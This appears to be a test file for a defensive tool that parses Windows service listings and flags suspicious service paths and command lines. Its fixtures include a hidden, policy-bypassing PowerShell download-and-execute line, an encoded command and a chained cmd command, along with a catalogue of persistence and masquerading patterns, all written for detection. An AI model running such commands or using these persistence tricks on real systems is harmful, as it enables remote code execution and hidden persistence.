import assert from "node:assert/strict";
import test from "node:test";

import {
  reviewServiceOutput,
  SERVICE_REVIEW_MAX_CHARACTERS,
} from "../site/.vitepress/theme/tools/service-review.js";
import { serviceReviewStatus } from "../site/.vitepress/theme/tools/service-status.js";

function review(records) {
  return reviewServiceOutput(JSON.stringify(records));
}

function signalIds(record) {
  return new Set(record.signals.map((signal) => signal.id));
}

test("reviews PowerShell JSON without depending on property casing", () => {
  const result = review([
    {
      name: "Updater",
      state: "Running",
      startname: "LocalSystem",
      pathname: "C:\\Users\\Public\\updater.exe -service",
      startmode: "Auto",
    },
    {
      Name: "EventLog",
      State: "Running",
      StartName: "NT AUTHORITY\\LocalService",
      PathName: "C:\\Windows\\System32\\svchost.exe -k LocalServiceNetworkRestricted",
    },
  ]);

  assert.equal(result.format, "json");
  assert.equal(result.records[0].name, "Updater");
  assert.equal(result.records[0].priority, "priority");
  assert.ok(signalIds(result.records[0]).has("user-writable-location"));
  assert.equal(result.records[1].priority, "baseline");
});

test("parses ConvertTo-Csv output with commas and escaped quotes", () => {
  const result = reviewServiceOutput([
    '"Name","State","StartName","PathName"',
    '"OddSvc","Running","LocalSystem","\\\\server\\share\\service.exe --label ""north, east"""',
  ].join("\n"));

  assert.equal(result.format, "csv");
  assert.equal(result.records[0].pathName, '\\\\server\\share\\service.exe --label "north, east"');
  assert.ok(signalIds(result.records[0]).has("network-path"));
});

test("parses the aligned table after a prompt and keeps incomplete paths unclassified", () => {
  const result = reviewServiceOutput(`
PS C:\\Users\\tony> Get-CimInstance Win32_Service | Select-Object Name, State, StartName, PathName

Name              State   StartName                   PathName
----              -----   ---------                   --------
AppHostSvc        Running localSystem                 C:\\Windows\\system32\\svchost.exe -k apphost
CentralAdminAgent Stopped LocalSystem                 "C:\\Program Files (x86)\\fiScanner\\Scann...
LSM               Running
`);

  assert.equal(result.format, "table");
  assert.equal(result.records.length, 3);
  assert.ok(!result.records.some((record) => record.name === "Get-CimInstance"));

  const truncated = result.records.find((record) => record.name === "CentralAdminAgent");
  assert.equal(truncated.priority, "unclassified");
  assert.deepEqual([...signalIds(truncated)], ["truncated-path"]);

  const missing = result.records.find((record) => record.name === "LSM");
  assert.equal(missing.priority, "unclassified");
  assert.ok(signalIds(missing).has("missing-path"));
});

test("catalogues unusual service image locations and path forms", () => {
  const cases = [
    ["Profile", "C:\\Users\\tony\\AppData\\Roaming\\svc.exe", "user-writable-location"],
    ["Public", "C:\\Users\\Public\\svc.exe", "user-writable-location"],
    ["ProgramData", "C:\\ProgramData\\Vendor\\svc.exe", "programdata-location"],
    ["Temp", "C:\\Windows\\Temp\\svc.exe", "temporary-location"],
    ["Recycle", "C:\\$Recycle.Bin\\svc.exe", "persistence-prone-location"],
    ["Tasks", "C:\\Windows\\Tasks\\svc.exe", "persistence-prone-location"],
    ["Spool", "C:\\Windows\\System32\\spool\\drivers\\color\\svc.exe", "persistence-prone-location"],
    ["WebRoot", "C:\\inetpub\\wwwroot\\svc.exe", "persistence-prone-location"],
    ["Unc", "\\\\server\\share\\svc.exe", "network-path"],
    ["Device", "\\\\?\\C:\\ProgramData\\svc.exe", "device-path"],
    ["Relative", "bin\\svc.exe", "relative-path"],
    ["Environment", "%ProgramData%\\Vendor\\svc.exe", "environment-path"],
    ["Traversal", "C:\\Program Files\\Vendor\\..\\Temp\\svc.exe", "path-traversal"],
    ["Ads", "C:\\ProgramData\\Vendor\\host.txt:svc.exe", "alternate-data-stream"],
    ["Unicode", "C:\\ProgramData\\Vendor\\invoice\u202Efdp.exe", "unicode-control"],
    ["DoubleExtension", "C:\\ProgramData\\Vendor\\invoice.pdf.exe", "double-extension"],
    ["Document", "C:\\ProgramData\\Vendor\\payload.docx", "non-service-payload"],
    ["Masquerade", "C:\\ProgramData\\Vendor\\svch0st.exe", "masquerading-image"],
  ];

  const result = review(cases.map(([Name, PathName]) => ({
    Name,
    State: "Running",
    StartName: "LocalSystem",
    PathName,
  })));

  for (const [name, , expected] of cases) {
    const record = result.records.find((entry) => entry.name === name);
    assert.ok(signalIds(record).has(expected), `${name} should emit ${expected}`);
  }
});

test("catalogues shell and command-line execution behavior", () => {
  const result = review([
    {
      Name: "PowerShellPolicy",
      State: "Running",
      StartName: "LocalSystem",
      PathName: 'powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "iex (iwr http://10.0.0.1/a)"',
    },
    {
      Name: "CmdChain",
      State: "Running",
      StartName: "LocalSystem",
      PathName: "cmd.exe /c whoami > C:\\ProgramData\\result.txt && calc.exe",
    },
    {
      Name: "ScriptPayload",
      State: "Stopped",
      StartName: "LocalSystem",
      PathName: "C:\\ProgramData\\Vendor\\start.ps1",
    },
  ]);

  const powershell = signalIds(result.records.find((record) => record.name === "PowerShellPolicy"));
  for (const expected of [
    "script-host",
    "encoded-or-download-command",
    "hidden-window",
    "policy-bypass",
    "inline-command",
  ]) assert.ok(powershell.has(expected), `PowerShellPolicy should emit ${expected}`);

  const cmd = signalIds(result.records.find((record) => record.name === "CmdChain"));
  assert.ok(cmd.has("script-host"));
  assert.ok(cmd.has("inline-command"));
  assert.ok(cmd.has("command-chaining"));

  assert.ok(signalIds(result.records.find((record) => record.name === "ScriptPayload")).has("script-payload"));
});

test("treats a quoted Program Files vendor service as context, not a suspicious path", () => {
  const result = review({
    Name: "VendorAgent",
    State: "Running",
    StartName: "LocalSystem",
    PathName: '"C:\\Program Files\\Vendor\\agent.exe" --service',
  });
  const record = result.records[0];

  assert.equal(record.priority, "context");
  assert.deepEqual([...signalIds(record)], ["privileged-third-party"]);
});

test("reports an unquoted privileged path without claiming exploitability", () => {
  const result = review({
    Name: "VendorAgent",
    State: "Running",
    StartName: "LocalSystem",
    PathName: "C:\\Program Files\\Vendor Agent\\agent.exe --service",
  });

  const signal = result.records[0].signals.find((entry) => entry.id === "unquoted-path");
  assert.ok(signal);
  assert.match(signal.detail, /does not establish exploitability/i);
});

test("does not run path rules against an ellipsized command", () => {
  const result = review({
    Name: "Unknown",
    State: "Running",
    StartName: "LocalSystem",
    PathName: "C:\\Users\\Public\\svc...",
  });

  assert.equal(result.records[0].priority, "unclassified");
  assert.deepEqual([...signalIds(result.records[0])], ["truncated-path"]);
});

test("prioritizes encoded shell commands and unexpected built-in images", () => {
  const result = review([
    {
      Name: "JobRunner",
      State: "Running",
      StartName: "LocalSystem",
      PathName: '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -EncodedCommand SQBFAFgA',
    },
    {
      Name: "Spooler",
      State: "Running",
      StartName: "LocalSystem",
      PathName: "C:\\Windows\\System32\\notspooler.exe",
    },
  ]);

  assert.ok(result.records.every((record) => record.priority === "priority"));
  assert.ok(result.records.flatMap((record) => [...signalIds(record)]).includes("encoded-or-download-command"));
  assert.ok(result.records.flatMap((record) => [...signalIds(record)]).includes("unexpected-system-service-image"));
});

test("treats a stopped defense service as a baseline question, not a verdict", () => {
  const result = review({
    Name: "WinDefend",
    State: "Stopped",
    StartName: "LocalSystem",
    PathName: '"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe"',
  });

  const signal = result.records[0].signals.find((entry) => entry.id === "defense-service-stopped");
  assert.match(signal.detail, /another security product may explain/i);
});

test("rejects malformed and oversized input", () => {
  assert.match(reviewServiceOutput("not a service table").error, /No supported service table/);
  assert.match(reviewServiceOutput("x".repeat(SERVICE_REVIEW_MAX_CHARACTERS + 1)).error, /exceeds/);
});

test("status copy is bounded and includes every bucket", () => {
  const status = serviceReviewStatus({
    records: [{}, {}],
    counts: { priority: 1, investigate: 0, context: 0, unclassified: 1, baseline: 0 },
  });
  assert.equal(status, "Review complete. 2 records: 1 priority, 0 investigate, 0 context, 1 unclassified, 0 baseline-looking.");
  assert.ok(status.length < 140);
});
